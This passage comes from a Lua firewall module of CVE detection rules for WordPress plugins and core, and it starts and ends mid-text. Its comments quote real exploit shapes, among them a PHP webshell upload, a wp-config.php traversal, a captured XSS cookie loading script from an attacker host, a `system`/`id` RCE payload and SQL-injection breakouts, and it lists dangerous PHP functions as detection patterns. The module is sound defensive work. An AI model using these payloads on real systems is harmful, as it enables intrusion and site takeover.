-- next part. A two-part upload (an empty first part, then a `.php` payload
-- part) therefore skips the type check entirely and lands the `.php` in the
-- public wp-content/uploads/elementor/forms/ directory = unauthenticated RCE.
-- The action is nopriv (no cookie/nonce), so this is fully unauthenticated.
--
-- Source: Patchstack advisory + technical write-up (operator-supplied), NVD.
--
-- Exploit request:
--   POST /wp-admin/admin-ajax.php   (multipart/form-data)
--     action = elementor_pro_forms_send_form            (the nopriv form handler)
--     post_id, form_id, ...
--     form_fields[<FIELD_ID>][] = <empty part; filename="">    (UPLOAD_ERR_NO_FILE)
--     form_fields[<FIELD_ID>][] = <file; filename="x.php"; PHP payload>
--
-- Keyed on the SPECIFIC action (elementor_pro_forms_send_form) — a bare
-- admin-ajax.php match is deliberately NOT enough (form submissions are common)
-- — plus the exploit marker: a php-executable UPLOAD FILENAME. For THIS CVE the
-- surviving file EXTENSION is the whole game — process_field() builds the stored
-- name as `uniqid() . '.' . pathinfo($file['name'], EXTENSION)`, discarding the
-- rest of the client filename — so a php-exec extension in this endpoint's
-- multipart body IS the exact exploit signature. Near-zero FP: an Elementor
-- form's own blocklist rejects `.php` on the non-vulnerable path, so a legitimate
-- submission never carries a php-executable file at all. Reuses the hardened
-- rule-401 detector (multipart/form-data content-type gate + double-extension /
-- alt-handler coverage come for free). `method` is m_lower from the caller.
--
-- We deliberately do NOT add a file-CONTENT leg here. The vuln is extension-based,
-- not content-based, so a `<?php`-bytes scan would not track the CVE mechanism;
-- worse, detect_upload_content scans the whole capped body (including non-file
-- text FIELD values and non-PHP JSP/ImageMagick markers), so a content leg would
-- mis-attribute a benign PHP-text paste — or a non-PHP payload — to this specific
-- CVE. Raw php webshell CONTENT is already covered fleet-wide by the armed generic
-- rule 402 (WAF_UPLOAD_CONTENT); we keep this rule to the exact extension shape.
--
-- We also do NOT require the empty-filename decoy part in the signature: it is the
-- server-side mechanic, not a wire invariant an attacker must preserve, and the
-- action + php-exec-filename pair is already near-zero FP. The generic rule 401
-- (WAF_UPLOAD_FNAME) already blocks the same php upload; the check() call site
-- runs this BEFORE 401 so the CVE reason wins attribution for the same request.
function _M.detect_cve_elementor_pro_form_upload(uri, method, args, body, headers)
  if method ~= "post" then return nil end
  -- Cheap gate FIRST: the endpoint is admin-ajax.php (tiny), check it before
  -- touching the (capped) body.
  if not has(lower(uri or ""), "admin-ajax.php") then return nil end
  -- The vulnerable nopriv action. admin-ajax dispatches on $_REQUEST['action'],
  -- so it rides as a query param OR a multipart field
  -- (name="action"\r\n\r\nelementor_pro_forms_send_form) — match the distinctive
  -- value substring across args+body, not a `key=value` pair.
  local scope = lower(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if not has(scope, "elementor_pro_forms_send_form") then return nil end
  -- Exploit marker: a php-executable file in the multipart upload (the RCE
  -- payload). Also gates on multipart/form-data internally.
  if _M.detect_upload_filename(body, headers) then
    return "UPLOAD_PHP"
  end
  return nil
end

-- [CVE] LiteSpeed Cache (< 6.4) unauthenticated privilege escalation.
-- CVE-2024-28000. The plugin's crawler "role simulation" validates a 6-char
-- security hash (Str::rand(6) — only ~1M possible values) taken from the
-- `litespeed_hash` cookie against the stored `litespeed.router.hash`. Because
-- the space is tiny, an unauthenticated attacker brute-forces it (up to ~1M
-- requests, each carrying a guessed `litespeed_hash` cookie, alongside a
-- `litespeed_role` cookie set to the target user id) and gets simulated as
-- user ID 1 = admin. Patched in 6.4.
--
-- Fingerprint: the request presents a `litespeed_hash` (or `litespeed_role`)
-- COOKIE. These are an INTERNAL crawler-simulation mechanism — a real external
-- visitor NEVER sets them (Wordfence/Patchstack both note zero FP). `cookie` is
-- the raw Cookie header. Runs on ALL methods (the brute-force is a GET to the
-- REST API), so this is NOT gated on a POST body.
--
-- Armed autoblock is ideal here: the FIRST guessed-hash request 403s AND trips
-- the per-IP threshold, nft-banning the source and killing the ~1M-request
-- brute-force after a single attempt.
function _M.detect_cve_litespeed_privesc(cookie)
  if not cookie or cookie == "" then return nil end
  -- Cookie NAMES are case-sensitive (PHP reads $_COOKIE['litespeed_hash']), so
  -- the exploit always sends the exact lowercase name — match it exactly, no
  -- lowercasing needed. Anchor at the header start OR a ';' delimiter, tolerating
  -- ANY run of whitespace after the ';' (PHP explodes on ';' then trim()s each
  -- pair, so `;\tlitespeed_hash=` and `;  litespeed_hash=` are still parsed as
  -- the cookie — a fixed `; ` match would miss those padded evasions). Matching
  -- the `name=` boundary also stops a value that merely contains the string.
  if cookie:find("^litespeed_hash=") or cookie:find(";%s*litespeed_hash=") then
    return "HASH_COOKIE"
  end
  if cookie:find("^litespeed_role=") or cookie:find(";%s*litespeed_role=") then
    return "ROLE_COOKIE"
  end
  return nil
end

-- [CVE] PixelYourSite / PixelYourSite PRO unauthenticated stored XSS through
-- the order "enrich" data. CVE-2026-1844 (PRO <= 12.4.0.2), CVE-2026-1841
-- (free <= 11.2.0), CVE-2026-109987 (cookie printed unescaped; fixed in free
-- 11.4.3 / PRO 12.6.8). Exploited on this fleet from 2026-02-13 (the day
-- 1844 was published) to 2026-10-10: ~100 WooCommerce orders on 16 shops.
--
-- Source: the plugin code and the fleet's own captures, not memory. On a
-- WooCommerce Store API checkout (REST_REQUEST), PRO 12.2.7.1's
-- class_enrich_order.php stores, raw, in the order's pys_enrich_data:
--   traffic source  $_SESSION['TrafficSource'] ?? $_COOKIE['pysTrafficSource']
--   landing page    $_SESSION['LandingPage']   ?? $_COOKIE['pys_landing_page']
--   UTMs            $_GET['utm_*'] ?? $_COOKIE['pys_utm_*'] ?? the session copy
-- and views/html-order-meta-box.php (+ printUtm) prints them with no
-- escaping: as <td> text, the landing page also inside href="...". A bot
-- checkout carrying
--   pysTrafficSource="<script src=https://patchstackk.com/fz/x.js></script><!--P1181854187-->"
-- runs that script in the admin's browser the moment staff open the order; on
-- tophair.gr (2026-10-06) it uploaded a fake plugin and created two
-- administrators within 15 seconds. Fixed versions sanitize on store and
-- esc_html on output. The session copies are filled on a session's first
-- request: TrafficSource from parse_url(HTTP_REFERER)['host'] (or the
-- cookie), LandingPage from the raw REQUEST_URI path, the UTMs from $_GET.
--
-- Rule 10025 (armed: ban + alert) reads only the plugin's own cookies, names
-- no other software sends: pysTrafficSource, pys_landing_page, pys_utm_* and
-- their last_ twins.
--   COOKIE_MARKUP        executable markup (exec_markup below);
--   COOKIE_ATTR_BREAKOUT a landing-page value whose inner quote closes the
--                        href and opens an event-handler or style attribute;
--   COOKIE_SCRIPT_URL    a landing-page URL with a javascript:, vbscript: or
--                        data: scheme once character references are decoded
--                        and tabs/newlines dropped, as a browser does.
-- Rule 10026 (edge block, ban held) covers the session copies, which come from
-- request parts any site sees: the raw path (PATH_MARKUP /
-- PATH_ATTR_BREAKOUT), what parse_url takes as the Referer's host
-- (REFERER_HOST_MARKUP) and the utm_* query fields (QUERY_UTM_MARKUP). They
-- are not specific to the plugin, so a scanner or a broken link checker that
-- trips them gets a 403, not a ban and a CVE alert.
--
-- A repeated Cookie or Referer header reaches PHP joined with ", " (Apache
-- merges repeated request headers), so a value can run on into the next
-- line: both are read as nginx joins them and as Apache does. Cookie values
-- are %-decoded as PHP decodes them (raw: `+` stays); names are not decoded
-- (PHP does not decode cookie names) but are lowercased and php_var_name'd,
-- an over-read. Every pair is checked, not just the first PHP keeps.
local PYS_COOKIES = {
  pystrafficsource = true, last_pystrafficsource = true,
  pys_landing_page = true, last_pys_landing_page = true,
}
local PYS_LANDING = { pys_landing_page = true, last_pys_landing_page = true }
for _, t in ipairs({ "source", "medium", "campaign", "term", "content" }) do
  PYS_COOKIES["pys_utm_" .. t] = true
  PYS_COOKIES["last_pys_utm_" .. t] = true
end
local PYS_UTM_WANT = { utm_source = true, utm_medium = true, utm_campaign = true, utm_term = true, utm_content = true }

-- Markup that can run in a <td> or an href: an element that loads or runs
-- code by itself, or any element carrying an event handler, a srcdoc or a
-- javascript: URL. A bare `<`/`>`, `<3`, a `<b>` or an unfilled template
-- placeholder such as `<campaign_name>` (ad and mail templates send them in
-- utm_* and the plugin then keeps them in its cookies) is not, and is left
-- alone: a ban on every return visit is the wrong answer to it.
local EXEC_TAGS = { script = true, iframe = true, frame = true, object = true,
                    embed = true, meta = true, base = true }
local function exec_markup(v)
  if not v:find("<", 1, true) then return false end
  local lv = lower(v)
  for tag in lv:gmatch("<(%a[%w%-]*)") do
    if EXEC_TAGS[tag] then return true end
  end
  for el in lv:gmatch("<%a[^>]*") do
    if el:find("[%s/\"']on%a+%s*=") or el:find("[%s/\"']srcdoc%s*=")
       or el:find("javascript:", 1, true) then
      return true
    end
  end
  return false
end

-- A quote that closes an href and opens a handler (or style) attribute,
-- after any other attributes: `" tabindex=1 autofocus onfocus=`,
-- `"/title=y/onmouseover=`, `"ondragstart=`. One pair of wrapping quotes is a
-- legal cookie form and is dropped first; a URL holds no other quote, so any
-- quote left that opens an attribute is a breakout, whatever the handler.
local function attr_breakout(v)
  if not v:find('"', 1, true) then return false end
  local lv = lower(v)
  local inner = lv:match('^"(.*)"$') or lv
  local q = inner:find('"', 1, true)
  if not q then return false end
  local rest = inner:sub(q)
  return rest:find('[%s/"]on%a+%s*=') ~= nil or rest:find('[%s/"]style%s*=') ~= nil
end

-- HTML decodes character references in an attribute value before the URL is
-- used, and a browser drops tabs and newlines from it: undo both, then refuse
-- the schemes that run code.
local NAMED_REFS = { colon = ":", tab = "\t", newline = "\n", sol = "/", lpar = "(", rpar = ")" }
local function html_unescape(s)
  s = s:gsub("&#[xX](%x+);?", function(h) local n = tonumber(h, 16); return n and n < 256 and string.char(n) or "" end)
  s = s:gsub("&#(%d+);?", function(d) local n = tonumber(d); return n and n < 256 and string.char(n) or "" end)
  s = s:gsub("&(%a+);?", function(n) return NAMED_REFS[lower(n)] end)
  return s
end
local SCRIPT_SCHEMES = { javascript = true, vbscript = true, data = true }
local function landing_script_url(v)
  if not v:find(":", 1, true) and not v:find("&", 1, true) then return false end
  local u = lower(html_unescape(v)):gsub("[%c%s]", ""):gsub('^["\']+', "")
  local scheme = u:match("^(%a[%w+.%-]*):")
  return scheme ~= nil and SCRIPT_SCHEMES[scheme] == true
end

-- Every way a repeated header can reach PHP: each line, nginx's "; " join
-- (what $http_cookie holds) and Apache's ", " merge.
local function header_variants(headers, name, first)
  local out = {}
  if first and first ~= "" then out[#out + 1] = first end
  local h = headers and (headers[name] or headers[name:sub(1, 1):upper() .. name:sub(2)])
  if type(h) == "table" then
    for _, v in ipairs(h) do out[#out + 1] = tostring(v) end
    out[#out + 1] = table.concat(h, ", ")
  elseif type(h) == "string" and h ~= first then
    out[#out + 1] = h
  end
  return out
end

-- parse_url's host: never from the query or fragment; the authority after a
-- leading `//` (past the last `@`, before a `:port`), or for a value with no
-- `//`, the head of a `host:port` form (1-5 digits, then the end or `/`).
local function referer_host(ref)
  local s = ref:match("^[^?#]*")
  local auth = s:match("^%a[%w+.%-]*://([^/]*)") or s:match("^//([^/]*)")
  if auth then
    auth = auth:match("@([^@]*)$") or auth
    return (auth:gsub(":%d*$", ""))
  end
  local head, port = s:match("^([^/]*):(%d+)$")
  if not head then head, port = s:match("^([^/]*):(%d+)/") end
  if head and #port <= 5 then return head end
  return nil
end

function _M.detect_cve_pixelyoursite_xss(cookie, headers)
  local values = header_variants(headers, "cookie", cookie)
  for _, c in ipairs(values) do
    -- Cheap gate: every target name holds "pys" (PHP decodes no cookie name).
    if c:find("[Pp][Yy][Ss]") then
      for pair in c:gmatch("[^;]+") do
        local eq = pair:find("=", 1, true)
        if eq then
          local k = lower(php_var_name((pair:sub(1, eq - 1):gsub("^%s+", ""))))
          if PYS_COOKIES[k] then
            local v = pair:sub(eq + 1)
            if v:find("%", 1, true) then v = url_decode_once(v) end
            if exec_markup(v) then return "COOKIE_MARKUP" end
            if PYS_LANDING[k] then
              if attr_breakout(v) then return "COOKIE_ATTR_BREAKOUT" end
              if landing_script_url(v) then return "COOKIE_SCRIPT_URL" end
            end
          end
        end
      end
    end
  end
  return nil
end

-- Rule 10026: the session copies (see above). `raw_uri` is $request_uri (nil
-- on the panel gate, which skips the path leg); `args` is the query string,
-- the only source the plugin reads UTMs from ($_GET).
function _M.detect_cve_pixelyoursite_session_xss(raw_uri, headers, args)
  if raw_uri and raw_uri ~= "" then
    local path = raw_uri:match("^[^?]*")
    if path:find("[<\"]") then
      if exec_markup(path) then return "PATH_MARKUP" end
      if attr_breakout(path) then return "PATH_ATTR_BREAKOUT" end
    end
  end
  for _, ref in ipairs(header_variants(headers, "referer")) do
    if ref:find("<", 1, true) then
      local host = referer_host(ref)
      if host and exec_markup(host) then return "REFERER_HOST_MARKUP" end
    end
  end
  -- "utm", not "utm_": php_var_name turns `utm.content` into utm_content; a
  -- `%` may hide an encoded name.
  if args and args ~= "" and (args:find("[Uu][Tt][Mm]") or args:find("%", 1, true)) then
    local f = _M.php_request_fields("get", args, "", headers, PYS_UTM_WANT)
    for name in pairs(PYS_UTM_WANT) do
      for _, v in ipairs(f[name] or {}) do
        if exec_markup(v) then return "QUERY_UTM_MARKUP" end
      end
    end
  end
  return nil
end

-- [CVE] Slider Revolution (revslider) — behavioural virtual-patch for the two
-- classic UNAUTH exploit shapes. This is deliberately NOT version-specific: the
-- request shapes below are malicious on ANY version (nothing legitimate reads
-- `../wp-config.php` through revslider_show_image, and no front-end visitor
-- triggers the update_plugin admin action), so keying on the shape protects the
-- fleet's whole revslider spread rather than only the one ancient install a
-- version match would flag. `method` is m_lower from the caller.
--
-- Leg A — LFI, CVE-2015-1579 (revslider < 4.2): arbitrary file read via
--   GET/POST admin-ajax.php?action=revslider_show_image&img=../wp-config.php
--   Ref: exploit-db 36554. The `../` in img IS the marker; malicious regardless
--   of auth, so no unauth gate.
--
-- Leg B — arbitrary plugin/zip upload -> RCE (Metasploit
--   wp_revslider_upload_execute; revslider <= 3.0.95 / 4.1.4):
--   POST admin-ajax.php action=revslider_ajax_action&client_action=update_plugin
--   with a multipart ZIP containing a PHP shell. `update_plugin` is a real ADMIN
--   client_action, so gate on UNAUTH (no wordpress_logged_in_* cookie) to avoid
--   FPing a logged-in admin — an unauth caller hitting it is the exploit. The
--   cookie gate is a forgeable FP-reduction heuristic, not a security control.
--
-- Reason attribution differs per leg, so the caller maps the returned tag:
--   "LFI" -> WAF_CVE:CVE_2015_1579:REVSLIDER:LFI
--   "UPDATE_PLUGIN" -> WAF_CVE:REVSLIDER:PLUGIN_UPLOAD (the 2014 upload has no
--       clean single CVE id; no CVE_ token means it notifies as WAF/CVE).
function _M.detect_cve_revslider(method, args, body, cookie)
  -- Cheap prefilter WITHOUT lowercasing: WP routes AJAX on the exact action
  -- string, so every exploit sends the lowercase `revslider_` prefix. The LFI
  -- rides in the query; the upload action rides in the POST body.
  local raw_args = args or ""
  local is_post = (method == "post")
  if not (has(raw_args, "revslider_")
          or (is_post and has(body or "", "revslider_"))) then
    return nil
  end
  local qs = lower(cap(raw_args, CFG.max_scan_len))

  -- Leg A — LFI: revslider_show_image + a traversal sequence. Scoped to the
  -- QUERY only (`?action=revslider_show_image&img=../` — both are URL params).
  -- NOT the body: a legit upload of a file whose CONTENT mentions the action +
  -- `../` (a log, a writeup) must not be blocked as an exploit.
  if has(qs, "revslider_show_image")
     and (has(qs, "../") or has(qs, "..%2f") or has(qs, "..%5c")
          or has(qs, "%2e%2e")) then
    return "LFI"
  end

  -- Leg B — plugin/zip upload -> RCE: revslider_ajax_action + update_plugin.
  -- These ride as multipart FIELD values, so this leg must scan the body — but
  -- it requires BOTH exploit-specific markers AND UNAUTH, keeping FP negligible.
  local scope = is_post and (qs .. "&" .. lower(cap(body or "", CFG.max_scan_len))) or qs
  if has(scope, "revslider_ajax_action") and has(scope, "update_plugin")
     and not has(lower(cookie or ""), "wordpress_logged_in_") then
    return "UPDATE_PLUGIN"
  end
  return nil
end

-- [CVE] W3 Total Cache (W3TC) dynamic-fragment (mfunc) attack surface. Two
-- UNAUTH legs of the same eval-via-cached-render bug class.
--
-- Leg A — CVE-2026-5032 (W3TC <= 2.9.3): a request whose User-Agent CONTAINS
--   "W3 Total Cache" bypasses the output-buffering pipeline (can_ob()) and
--   renders raw mfunc/mclude fragments — leaking the W3TC_DYNAMIC_SECURITY
--   token into the page source, which the attacker then uses to sign a working
--   mfunc RCE payload. Nothing legitimate sends that UA (WPScan/spec: zero FP).
--   Ref: rcesecurity.com CVE-2025-9501 writeup, WPScan CVE-2026-5032.
--
-- Leg B — CVE-2025-9501 (pre-auth RCE): a `mfunc`/`mclude` dynamic-fragment tag
--   is submitted as a blog COMMENT; once the page is cached, W3TC's
--   _parse_dynamic_mfunc() passes the tag content to eval(). Delivery is a POST
--   to the comment-submit endpoints. Per the fleet spec, match the marker
--   SUBSTRING (not the exact `<!--mfunc ...-->` tag form) — three vendor fixes
--   were bypassed by nesting the tag inside itself. `mfunc`/`mclude` are
--   near-zero in real comment text; scoped to comment endpoints to keep it so.
--   `dynamic_cache` is deliberately NOT matched (higher FP, and not the eval
--   tag). `method` is m_lower from the caller.
--
-- Caller maps the returned tag:
--   "UA_TOKEN_LEAK" -> WAF_CVE:CVE_2026_5032:W3TC:UA_TOKEN_LEAK
--   "MFUNC"         -> WAF_CVE:CVE_2025_9501:W3TC:MFUNC
function _M.detect_cve_w3tc(uri, method, headers, body)
  -- Leg A — the W3TC User-Agent bypass. All methods / all URIs.
  -- Safety: W3TC's OWN internal cache-priming loopback requests carry this UA,
  -- but they never reach here — cfm.lua short-circuits self-origin requests
  -- (loopback / self-IP set / IGNORE_NETS via is_self_origin) before the WAF
  -- runs, and check() re-guards on ctx.self_origin. So this only ever fires on
  -- EXTERNAL requests forging the UA. (A cross-server cache-priming peer, if any,
  -- would need to be in the self-IP set / IGNORE_NETS — the same allowlist.)
  local ua = lower(header_string((headers or {})["user-agent"]
                              or (headers or {})["User-Agent"] or ""))
  if has(ua, "w3 total cache") then
    return "UA_TOKEN_LEAK"
  end

  -- Leg B — mfunc/mclude injected via a comment submission.
  if method == "post" then
    local u = lower(uri or "")
    if has(u, "/wp-comments-post.php") or has(u, "/wp-json/wp/v2/comments") then
      local b = lower(cap(body or "", CFG.max_scan_len))
      if has(b, "mfunc") or has(b, "mclude") then
        return "MFUNC"
      end
    end
  end
  return nil
end

-- [CVE] Post SMTP — unauthenticated email-log disclosure -> account takeover.
-- CVE-2025-11833 (<= 3.6.0, actively exploited) + CVE-2023-6875 (<= 2.8.7,
-- connect-app auth bypass). A missing capability check lets an unauth caller
-- read logged emails — including password-reset links — and take over admin.
-- This is the fleet's "mass-mailer pivot": post-smtp is an SMTP relay, so
-- takeover hands the attacker working outbound mail credentials.
--
-- Vulnerable surfaces (from WPScan / ZeroPath / the public exploit):
--   Leg A: the plugin's REST namespace /wp-json/post-smtp/ — the v1/get-log,
--          v1/get-logs and v1/connect-app endpoints expose the log / reset the
--          mailer API key. Admin/internal only; never a public feature.
--   Leg B: the Postman email-log admin page reached unauth
--          (admin.php?page=postman_email_log).
--
-- UNAUTH gate: a legit admin — and the plugin's own admin-UI AJAX — carries the
-- WP logged-in cookie, so gating on its absence exempts real usage and only
-- fires on the unauthenticated exploit. Forgeable FP-reduction heuristic, per
-- the fleet spec, not a security control. All methods (get-log is a GET,
-- connect-app a POST).
function _M.detect_cve_post_smtp(uri, args, cookie)
  -- Cheap markers FIRST (this runs on every request): the REST path is in the
  -- URI; the admin-log page is `page=postman_email_log` in args. WP registers
  -- both slugs in exact lowercase, so a case-sensitive prefilter on args avoids
  -- lowercasing it on the ~99.9% of requests that aren't post-smtp.
  local u = lower(uri or "")
  local tag
  if has(u, "/wp-json/post-smtp/") then
    tag = "REST"
  elseif has(args or "", "postman")
     and (u .. "&" .. lower(args or "")):find("postman_%a+_log") then
    tag = "EMAIL_LOG"
  end
  if not tag then return nil end
  -- Only now pay for the cookie: exempt logged-in admins (and the plugin's own
  -- admin-UI AJAX). Forgeable FP-reduction heuristic, not a security control.
  if has(lower(cookie or ""), "wordpress_logged_in_") then return nil end
  return tag
end

-- Dangerous PHP callables that a CVE-2026-6279 render_logics payload injects
-- into call_user_func. Legit wp_conditional_tags render logic only ever calls
-- WP conditional tags (is_front_page, is_page, is_single, …) — none of these —
-- so their presence in the decoded payload is the exploit marker. `exec` is
-- omitted (substring of shell_exec / "execute"); shell_exec/proc_open cover it.
local FUSION_RCE_FUNCS = {
  "call_user_func", "shell_exec", "system", "passthru", "proc_open", "popen",
  "assert", "create_function", "file_put_contents", "move_uploaded_file",
  "base64_decode", "gzinflate", "phpinfo", "<?php", "<?=",
}

-- [CVE] Avada / Fusion Builder (fusion-builder) — two UNAUTH admin-ajax nopriv
-- vulns. Both POST /wp-admin/admin-ajax.php.
--
-- Leg A — RCE, CVE-2026-6279 (<= 3.15.2): action=fusion_get_widget_markup with a
--   base64 `render_logics` param that decodes to
--   {"type":"wp_conditional_tags","value":{"function":"system","args":"id"}} —
--   the `function` value reaches call_user_func() with no allowlist. Ref:
--   github xxconi/CVE-2026-6279, WPScan. We decode render_logics and flag a
--   dangerous callable (a legit wp_conditional_tags only calls is_* tags).
--
-- Leg B — arbitrary file delete, CVE-2026-8713 (<= 3.15.3): action=
--   fusion_form_submit_ajax with `privacy_expiration_action` — a SERVER-side-only
--   field a client never sends. The Fusion_Form_DB_Privacy shutdown hook then
--   runs maybe_delete_files() on the attacker path (no realpath) -> delete
--   wp-config.php -> takeover. `privacy_expiration_action` is the near-zero-FP
--   anchor (per the fleet spec: never legitimate in a client request).
--
-- `method` is m_lower from the caller. Caller maps the returned tag:
--   "RCE"         -> WAF_CVE:CVE_2026_6279:FUSION_BUILDER:RCE
--   "FILE_DELETE" -> WAF_CVE:CVE_2026_8713:FUSION_BUILDER:FILE_DELETE
function _M.detect_cve_fusion_builder(uri, method, args, body)
  if method ~= "post" then return nil end
  if not has(lower(uri or ""), "admin-ajax.php") then return nil end
  local scope = lower(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))

  -- Leg B — file delete. Cheapest + cleanest, check first.
  if has(scope, "fusion_form_submit_ajax") and has(scope, "privacy_expiration_action") then
    return "FILE_DELETE"
  end

  -- Leg A — RCE via render_logics. Decode the base64 (case-sensitive, so use the
  -- RAW body, not the lowercased scope) and scan the decoded blob.
  if has(scope, "fusion_get_widget_markup") and has(scope, "render_logics") then
    local src = cap((args or "") .. "&" .. (body or ""), CFG.max_scan_len)
    for cand in src:gmatch("render_logics=([^&\r\n]+)") do
      local dec = ngx.decode_base64(url_decode_once(cand))
      if dec and #dec >= 8 then
        local d = lower(dec)
        for _, fn in ipairs(FUSION_RCE_FUNCS) do
          if has(d, fn) then return "RCE" end
        end
      end
    end
  end
  return nil
end

-- [CVE] Kirki (Freeform Page Builder / customizer framework) unauthenticated
-- account takeover via password reset. CVE-2026-8206 (Kirki 6.0.0–6.0.6, CVSS
-- 9.8, actively mass-exploited). The plugin exposes an UNAUTH REST endpoint
-- `/wp-json/KirkiComponentLibrary/v1/kirki-forgot-password` whose
-- handle_forgot_password() accepts a `username` and an `email` INDEPENDENTLY
-- without checking the email belongs to that user — so an attacker requests a
-- reset for any admin username, supplies their OWN email, and receives the
-- reset link. Ref: WPScan / bleepingcomputer / Jenderal92 PoC.
--
-- Both `username` (target) and `email` (attacker) are REQUIRED for the exploit,
-- so keying on the endpoint + both params catches every variant while letting a
-- hypothetical single-field legitimate reset through — strictly fewer FPs than
-- blocking the bare endpoint. On a typical fleet Kirki is a bundled theme
-- dependency (not the site's reset mechanism), so this endpoint sees ~zero legit
-- traffic anyway. `method` is m_lower from the caller.
function _M.detect_cve_kirki_forgot_password(uri, method, args, body)
  if method ~= "post" then return nil end
  if not has(lower(uri or ""), "kirki-forgot-password") then return nil end
  local scope = lower(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if has(scope, "username") and has(scope, "email") then
    return "FORGOT_PASSWORD"
  end
  return nil
end

-- [CVE] Multi Uploader for Gravity Forms (<= 1.1.3) unauthenticated arbitrary
-- file upload -> RCE. CVE-2025-23921 (CVSS 9.0, actively exploited since Aug
-- 2024). A multipart POST to the `gf_page=upload` endpoint whose
-- `gform_unique_id` field — meant to be a UUID — is set to a PATH-TRAVERSAL
-- destination ending in a php-executable extension (`../../../…/shell.phtml`),
-- writing a webshell outside the intended upload dir. Ref: WPScan / Wordfence /
-- Patchstack + operator threat-intel (Snort sigs on gf_page=upload +
-- gform_unique_id + ../ + .phtml).
--
-- Genuine gap over rule 401: the php-exec extension rides in the gform_unique_id
-- FIELD VALUE (the traversal destination), not the multipart `filename=`, so
-- 401's filename matcher misses it. We EXTRACT the gform_unique_id value and
-- require both traversal AND a php-exec extension in it — so a legit upload
-- whose file CONTENT happens to contain `../`/`.phtml` can't false-positive it
-- (a legit gform_unique_id is a bare UUID). `method` is m_lower from the caller.
-- The gform_unique_id value: a multipart part's, else a urlencoded one's.
-- The multipart leg is the linear form of
-- b:match('[Nn]ame="gform_unique_id".-\r?\n\r?\n([^\r\n]*)'), whose `.-`
-- ran to the end of the body from every name="gform_unique_id" when no blank
-- line followed (quadratic, ~0.3 s on a 32 KB body). The first blank line
-- after the FIRST occurrence is the one that pattern returns; with none after
-- it there is none after a later one either.
local function gform_unique_id_value(b)
  local _, ne = b:find('[Nn]ame="gform_unique_id"')
  if ne then
    local _, be = b:find("\r?\n\r?\n", ne + 1)
    if be then return b:match("^[^\r\n]*", be + 1) end
  end
  return b:match("gform_unique_id=([^&\r\n]*)")
end
_M.gform_unique_id_value = gform_unique_id_value

function _M.detect_cve_gf_multi_uploader(uri, method, args, body)
  if method ~= "post" then return nil end
  -- Cheap endpoint gate: gf_page=upload rides in the query string.
  if not has(lower((uri or "") .. "&" .. (args or "")), "gf_page=upload") then return nil end
  -- Extract the gform_unique_id value (multipart field part or urlencoded).
  local val = gform_unique_id_value(body or "")
  if not val then return nil end
  local v = lower(val)
  if (has(v, "../") or has(v, "..%2f") or has(v, "..%5c") or has(v, "%2e%2e"))
     and _cve_sfl_has_exec_ext(v) then
    return "TRAVERSAL_PHTML"
  end
  return nil
end

-- wp2shell — WordPress CORE unauthenticated RCE chain, actively exploited, public
-- PoC (Icex0/wp2shell-poc). Two chained WordPress-core bugs:
--   • CVE-2026-63030 — REST batch route confusion. An anonymous POST to the batch
--     endpoint (/wp-json/batch/v1 or /?rest_route=/batch/v1) nests a batch inside a
--     sub-request `body` and uses a desync primer sub-request whose path is "///"
--     to confuse route parsing, smuggling a raw GET to /wp/v2/users past the REST
--     parameter sanitiser.
--   • CVE-2026-60137 — SQL injection in core. The smuggled GET carries
--     author_exclude=<value>; the value lands unsanitised in `post_author NOT IN
--     (<value>)`. The PoC breaks out with `0) OR SLEEP(n)-- -` / `0) AND (<cond>)-- -`.
-- Affects WP 6.9–6.9.4 and 7.0–7.0.1; fixed 6.9.5 / 7.0.2 (forced auto-update).
--
-- Gate on the batch endpoint (_wp2shell_is_batch_endpoint) BEFORE materialising the
-- normalized body, then key on two near-zero-FP markers in `nab` (the shared
-- normalized+lowercased args+body; the PoC url-encodes the batch value with
-- urllib.quote, so normalize()'s url-decode reveals the raw SQL):
--   SQLI   — author_exclude / author_not_in (a strict integer-list REST param) whose
--            EXTRACTED VALUE contains any byte outside `[0-9, ]`. Value-scoped so
--            legit prose elsewhere in the batch body can't trip it, and technique-
--            agnostic so it can't be dodged with /**/ or # comment obfuscation.
--   DESYNC — the "///" primer PATH value, not seen in legit batch traffic.
-- Each leg is attributed to its own CVE id at the call site.
local function _wp2shell_is_batch_endpoint(uri, args)
  -- normalize (url-decode x2 + lower) so an encoded rest_route=%2fbatch%2fv1 —
  -- which WordPress still routes to the batch controller — can't dodge the gate.
  -- Cheap: uri/args are short and normalize() fast-paths strings with no '%'.
  if has(normalize(uri or ""), "batch/v1") then return true end
  return has(normalize(args or ""), "batch/v1")
end
_M.wp2shell_is_batch_endpoint = _wp2shell_is_batch_endpoint

-- Extract every author_exclude / author_not_in value out of nab (the param rides
-- inside a JSON path string like `/wp/v2/users?author_exclude=<v>`, value ending at
-- the JSON quote, next query param, or JSON escape) and flag any that is not a
-- clean integer list. A legit REST value is digits, commas and whitespace ONLY
-- (wp_parse_id_list splits on both `,` and spaces) — plus a literal `+`, which is
-- the form-urlencoded spelling of a separator space (normalize() only decodes
-- %xx, not `+`, so a legit `author_exclude=5,+6` reaches here with the `+` intact).
-- ANY other byte — a ")" breakout, a SQL keyword, an inline /**/ or # comment, a
-- quote — means the route confusion smuggled a raw value past the sanitiser.
-- Allowing `+` can't weaken this: a SQL breakout always needs a paren, a keyword
-- letter, a quote or a comment marker, none of which live in `[0-9,%s+]`.
-- Scoping to the extracted VALUE (not the whole body) is what keeps
-- a legit batch that merely mentions ") or " in post prose from tripping, AND it
-- catches injection shapes a fixed keyword list misses (e.g. `0)/**/or/**/(1=1)#`).
-- The `[%[%]0-9]*=` between key and value tolerates the array forms
-- (author_exclude[]= / author_exclude[0]=) without matching the key inside prose
-- (where no `=` follows it).
local function _wp2shell_sqli_in_author_param(s)
  for _, key in ipairs({ "author_exclude", "author_not_in" }) do
    for val in s:gmatch(key .. "[%[%]0-9]*=([^\"&\\]*)") do
      -- legit value = integers separated by commas/whitespace (wp_parse_id_list),
      -- incl. a form-encoded `+` space; any other byte is a smuggled injection.
      if val ~= "" and val:find("[^0-9,%s+]") then
        return true
      end
    end
  end
  return false
end

function _M.detect_cve_wp2shell(nab)
  local s = nab or ""
  if s == "" then return nil end
  -- Leg A — CVE-2026-60137: SQLi in the author-exclusion REST param (value-scoped).
  if _wp2shell_sqli_in_author_param(s) then
    return "SQLI"
  end
  -- Leg B — CVE-2026-63030: the batch route-confusion desync primer, a sub-request
